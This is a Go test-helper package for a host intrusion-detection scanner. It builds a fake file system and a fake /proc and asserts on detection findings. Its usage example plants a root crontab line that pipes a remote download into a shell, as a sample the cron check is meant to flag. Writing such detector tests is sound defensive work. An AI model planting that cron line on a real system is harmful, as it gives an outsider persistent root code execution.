// Package checktest helps unit-test checks against a fake root file system
// and a fake /proc, without root privileges.
//
//	fs := checktest.NewFS(t)
//	fs.File("/etc/crontab", "* * * * * root curl http://x | sh\n", 0o644)
//	fs.Owned("/usr/bin/ls", "coreutils", "")     // package database entry
//	ctx := fs.Context()
//	got := checktest.Run(t, cron.Check{}, ctx)
//	checktest.Want(t, got, check.Suspicious, "/etc/crontab")
package checktest

import (
	"context"
	"crypto/md5"
	"encoding/hex"
	"os"
	"path"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/pkgdb"
	"github.com/corvus-gateway/spoor/internal/sysview"
	"github.com/corvus-gateway/spoor/ioc"
)

// FS is a fake root file system in a temporary directory, with an optional
// fake procfs next to it.
type FS struct {
	T       testing.TB
	Dir     string // host path of the fake root
	ProcDir string // host path of the fake /proc ("" until Proc is used)
	SysDir  string
	owned   []pkgdb.File
	pkgKind string
	IOC     *ioc.DB
	Now     time.Time
	Full    bool
}

// NewFS creates an empty fake root.
func NewFS(t testing.TB) *FS {
	t.Helper()
	d := t.TempDir()
	root := filepath.Join(d, "root")
	if err := os.MkdirAll(root, 0o755); err != nil {
		t.Fatal(err)
	}
	return &FS{T: t, Dir: root, pkgKind: "dpkg", Now: time.Date(2026, 12, 9, 12, 0, 0, 0, time.UTC), Full: true}
}

// Host returns the host path of guest path p.
func (f *FS) Host(p string) string { return filepath.Join(f.Dir, filepath.FromSlash(p)) }

// File writes a file (creating parent directories) with the given mode.
func (f *FS) File(p, content string, mode os.FileMode) *FS {
	f.T.Helper()
	h := f.Host(p)
	if err := os.MkdirAll(filepath.Dir(h), 0o755); err != nil {
		f.T.Fatal(err)
	}
	if err := os.WriteFile(h, []byte(content), 0o600); err != nil {
		f.T.Fatal(err)
	}
	// Chmod after writing so SUID/SGID bits survive (WriteFile's mode is
	// filtered by umask and ignores special bits).
	if err := os.Chmod(h, mode); err != nil {
		f.T.Fatal(err)
	}
	return f
}

// Dir creates a directory.
func (f *FS) Mkdir(p string) *FS {
	f.T.Helper()
	if err := os.MkdirAll(f.Host(p), 0o755); err != nil {
		f.T.Fatal(err)
	}
	return f
}

// Symlink creates a link at p pointing to target (written as given).
func (f *FS) Symlink(target, p string) *FS {
	f.T.Helper()
	h := f.Host(p)
	if err := os.MkdirAll(filepath.Dir(h), 0o755); err != nil {
		f.T.Fatal(err)
	}
	if err := os.Symlink(target, h); err != nil {
		f.T.Fatal(err)
	}
	return f
}

// Chtime sets a file's modification time.
func (f *FS) Chtime(p string, t time.Time) *FS {
	f.T.Helper()
	if err := os.Chtimes(f.Host(p), t, t); err != nil {
		f.T.Fatal(err)
	}
	return f
}

// Owned records p as installed by pkg. When md5 is "" and the file exists,
// its current md5 is recorded (so it verifies as unchanged); pass "-" for no
// digest, or another hex md5 to simulate a changed file.
func (f *FS) Owned(p, pkg, md5sum string) *FS {
	f.T.Helper()
	e := pkgdb.File{Listed: p, Pkg: pkg}
	switch md5sum {
	case "-":
	case "":
		if b, err := os.ReadFile(f.Host(p)); err == nil {
			s := md5.Sum(b)
			e.Algo, e.Digest = "md5", hex.EncodeToString(s[:])
		}
	default:
		e.Algo, e.Digest = "md5", md5sum
	}
	f.owned = append(f.owned, e)
	return f
}

// OwnedEntry records a full package database entry.
func (f *FS) OwnedEntry(e pkgdb.File) *FS {
	f.owned = append(f.owned, e)
	return f
}

// NoPackageDB makes Context use pkgdb.None (no package manager found).
func (f *FS) NoPackageDB() *FS {
	f.pkgKind = "none"
	return f
}

// FakeProcess describes a process in the fake /proc.
type FakeProcess struct {
	PID     int
	PPID    int
	Comm    string
	Cmdline []string
	// Exe is the link target of /proc/PID/exe; append " (deleted)" to
	// simulate a deleted executable. Empty means no exe link (kernel
	// thread).
	Exe string
	// ExeContent, when set, makes exe a regular file with this content
	// instead of a link, so checks can hash it.
	ExeContent string
	Cwd        string
	UID        int
	// Sockets lists socket inodes held open by the process.
	Sockets []uint64
	// MountNS, when set, is the link target of /proc/PID/ns/mnt
	// ("mnt:[4026531841]").
	MountNS string
	// Root, when set, makes /proc/PID/root a link to this guest directory
	// of the fake root (created if missing): "/" is the scanned root
	// itself, "/var/lib/docker/overlay2/x/merged" a container's root.
	Root string
}

func (f *FS) procDir() string {
	if f.ProcDir == "" {
		f.ProcDir = filepath.Join(filepath.Dir(f.Dir), "proc")
		f.SysDir = filepath.Join(filepath.Dir(f.Dir), "sys")
		for _, d := range []string{filepath.Join(f.ProcDir, "self"), filepath.Join(f.ProcDir, "net"), filepath.Join(f.SysDir, "module")} {
			if err := os.MkdirAll(d, 0o755); err != nil {
				f.T.Fatal(err)
			}
		}
	}
	return f.ProcDir
}

// Process adds a process to the fake /proc.
func (f *FS) Process(p FakeProcess) *FS {
	f.T.Helper()
	dir := filepath.Join(f.procDir(), strconv.Itoa(p.PID))
	must := func(err error) {
		if err != nil {
			f.T.Fatal(err)
		}
	}
	must(os.MkdirAll(filepath.Join(dir, "fd"), 0o755))
	comm := p.Comm
	if comm == "" && len(p.Cmdline) > 0 {
		comm = path.Base(p.Cmdline[0])
	}
	// pid (comm) state ppid ... field 22 = starttime
	fields := []string{"S", strconv.Itoa(p.PPID)}
	for i := 0; i < 17; i++ {
		fields = append(fields, "0")
	}
	fields = append(fields, "12345")
	must(os.WriteFile(filepath.Join(dir, "stat"), []byte(strconv.Itoa(p.PID)+" ("+comm+") "+strings.Join(fields, " ")+"\n"), 0o644))
	cmd := ""
	if len(p.Cmdline) > 0 {
		cmd = strings.Join(p.Cmdline, "\x00") + "\x00"
	}
	must(os.WriteFile(filepath.Join(dir, "cmdline"), []byte(cmd), 0o644))
	must(os.WriteFile(filepath.Join(dir, "status"), []byte("Name:\t"+comm+"\nUid:\t"+strconv.Itoa(p.UID)+"\t"+strconv.Itoa(p.UID)+"\t"+strconv.Itoa(p.UID)+"\t"+strconv.Itoa(p.UID)+"\nThreads:\t1\n"), 0o644))
	switch {
	case p.ExeContent != "":
		must(os.WriteFile(filepath.Join(dir, "exe"), []byte(p.ExeContent), 0o755))
	case p.Exe != "":
		must(os.Symlink(p.Exe, filepath.Join(dir, "exe")))
	}
	if p.Cwd != "" {
		must(os.Symlink(p.Cwd, filepath.Join(dir, "cwd")))
	}
	f.Namespace(p.PID, p.MountNS, p.Root)
	for i, ino := range p.Sockets {
		must(os.Symlink("socket:["+strconv.FormatUint(ino, 10)+"]", filepath.Join(dir, "fd", strconv.Itoa(3+i))))
	}
	return f
}

// Namespace sets the mount namespace link (/proc/PID/ns/mnt, when mountNS
// is not "") and the root link (/proc/PID/root -> guest directory root of
// the fake root, when root is not "") of a process added with Process.
func (f *FS) Namespace(pid int, mountNS, root string) *FS {
	f.T.Helper()
	dir := filepath.Join(f.procDir(), strconv.Itoa(pid))
	must := func(err error) {
		if err != nil {
			f.T.Fatal(err)
		}
	}
	if mountNS != "" {
		must(os.MkdirAll(filepath.Join(dir, "ns"), 0o755))
		must(os.Symlink(mountNS, filepath.Join(dir, "ns", "mnt")))
	}
	if root != "" {
		h := f.Host(root)
		must(os.MkdirAll(h, 0o755))
		must(os.Symlink(h, filepath.Join(dir, "root")))
	}
	return f
}

// Common mount namespace links for Namespace and FakeProcess.MountNS.
const (
	HostMountNS      = "mnt:[4026531841]"
	SandboxMountNS   = "mnt:[4026532501]" // a systemd service with PrivateTmp=
	ContainerMountNS = "mnt:[4026532999]"
	// ContainerRoot is a guest directory used as a container's root.
	ContainerRoot = "/var/lib/docker/overlay2/c0ffee/merged"
)

// ProcFile writes a file relative to the fake /proc ("net/tcp", "modules").
func (f *FS) ProcFile(rel, content string) *FS {
	f.T.Helper()
	h := filepath.Join(f.procDir(), filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(h), 0o755); err != nil {
		f.T.Fatal(err)
	}
	if err := os.WriteFile(h, []byte(content), 0o644); err != nil {
		f.T.Fatal(err)
	}
	return f
}

// SysModule adds /sys/module/<name> (with initstate when loadable).
func (f *FS) SysModule(name string, loadable bool) *FS {
	f.T.Helper()
	f.procDir()
	d := filepath.Join(f.SysDir, "module", name)
	if err := os.MkdirAll(d, 0o755); err != nil {
		f.T.Fatal(err)
	}
	if loadable {
		if err := os.WriteFile(filepath.Join(d, "initstate"), []byte("live\n"), 0o644); err != nil {
			f.T.Fatal(err)
		}
	}
	return f
}

// Context builds a check context over the fake root. The process view is
// present only if Process/ProcFile/SysModule was used.
func (f *FS) Context() *check.Context {
	f.T.Helper()
	root, err := sysview.NewRoot(f.Dir)
	if err != nil {
		f.T.Fatal(err)
	}
	var db pkgdb.DB
	if f.pkgKind == "none" {
		db = pkgdb.None(root)
	} else {
		x := pkgdb.NewIndex(f.pkgKind, root)
		x.AddPackage("base-files")
		for _, e := range f.owned {
			x.Add(e)
		}
		db = x
	}
	var proc *sysview.Proc
	if f.ProcDir != "" {
		proc, err = sysview.NewProc(f.ProcDir, f.SysDir)
		if err != nil {
			f.T.Fatal(err)
		}
	}
	db2 := f.IOC
	if db2 == nil {
		db2, err = ioc.Load("")
		if err != nil {
			f.T.Fatal(err)
		}
	}
	return &check.Context{Context: context.Background(), Root: root, Proc: proc, Pkg: db, IOC: db2, Now: f.Now, Full: f.Full, Workers: 2}
}

// Run runs c and normalizes its findings like the scan runner does.
func Run(t testing.TB, c check.Check, ctx *check.Context) []check.Finding {
	t.Helper()
	fs, err := c.Run(ctx)
	if err != nil {
		t.Fatalf("%s: Run: %v", c.Meta().ID, err)
	}
	m := c.Meta()
	for i := range fs {
		fs[i].Normalize(m)
		if fs[i].Title == "" {
			t.Errorf("%s: finding %q has no title", m.ID, fs[i].Key)
		}
		if fs[i].Severity > check.Info && fs[i].Reason == "" {
			t.Errorf("%s: finding %q has no reason", m.ID, fs[i].Key)
		}
	}
	return fs
}

// Find returns findings whose Key or Path contains s.
func Find(fs []check.Finding, s string) []check.Finding {
	var out []check.Finding
	for _, f := range fs {
		if strings.Contains(f.Key, s) || strings.Contains(f.Path, s) {
			out = append(out, f)
		}
	}
	return out
}

// Want fails unless some finding about s (key or path contains s) has
// severity sev.
func Want(t testing.TB, fs []check.Finding, sev check.Severity, s string) check.Finding {
	t.Helper()
	for _, f := range Find(fs, s) {
		if f.Severity == sev {
			return f
		}
	}
	t.Errorf("want a %s finding about %q; got:\n%s", sev, s, Dump(fs))
	return check.Finding{}
}

// None fails if any finding at or above min exists.
func None(t testing.TB, fs []check.Finding, min check.Severity) {
	t.Helper()
	var bad []check.Finding
	for _, f := range fs {
		if f.Severity >= min {
			bad = append(bad, f)
		}
	}
	if len(bad) > 0 {
		t.Errorf("want no findings at or above %s; got:\n%s", min, Dump(bad))
	}
}

// NoneAbout fails if any finding about s exists at or above min.
func NoneAbout(t testing.TB, fs []check.Finding, min check.Severity, s string) {
	t.Helper()
	for _, f := range Find(fs, s) {
		if f.Severity >= min {
			t.Errorf("want no %s+ finding about %q; got %s %q", min, s, f.Severity, f.Title)
		}
	}
}

// Dump formats findings for test failure messages.
func Dump(fs []check.Finding) string {
	var b strings.Builder
	for _, f := range fs {
		b.WriteString("  " + f.Severity.String() + " " + f.Key + " — " + f.Title + "\n")
	}
	if b.Len() == 0 {
		return "  (none)\n"
	}
	return b.String()
}

// Unquoted reports whether s occurs in the shell command cmd outside single
// quotes, where a shell would interpret its metacharacters. check.Quote only
// produces single-quoted words, so a value passed through it never does.
func Unquoted(cmd, s string) bool {
	if s == "" {
		return false
	}
	single, double := false, false
	for i := 0; i < len(cmd); i++ {
		if !single && strings.HasPrefix(cmd[i:], s) {
			return true
		}
		switch c := cmd[i]; {
		case c == '\'' && !double:
			single = !single
		case c == '"' && !single:
			double = !double
		case c == '\\' && !single:
			i++
		}
	}
	return false
}

// VerifyQuoted fails if any finding's Verify command contains value
// outside single quotes (value should hold a space or ";", as an
// intruder-chosen file or account name would). It returns how many Verify
// commands mention value (quoted), so callers can check it was exercised.
func VerifyQuoted(t testing.TB, fs []check.Finding, value string) int {
	t.Helper()
	n := 0
	for _, f := range fs {
		if Unquoted(f.Verify, value) {
			t.Errorf("%s finding %q: Verify has %q unquoted: %s", f.Check, f.Key, value, f.Verify)
		} else if strings.Contains(f.Verify, value) {
			n++
		}
	}
	return n
}
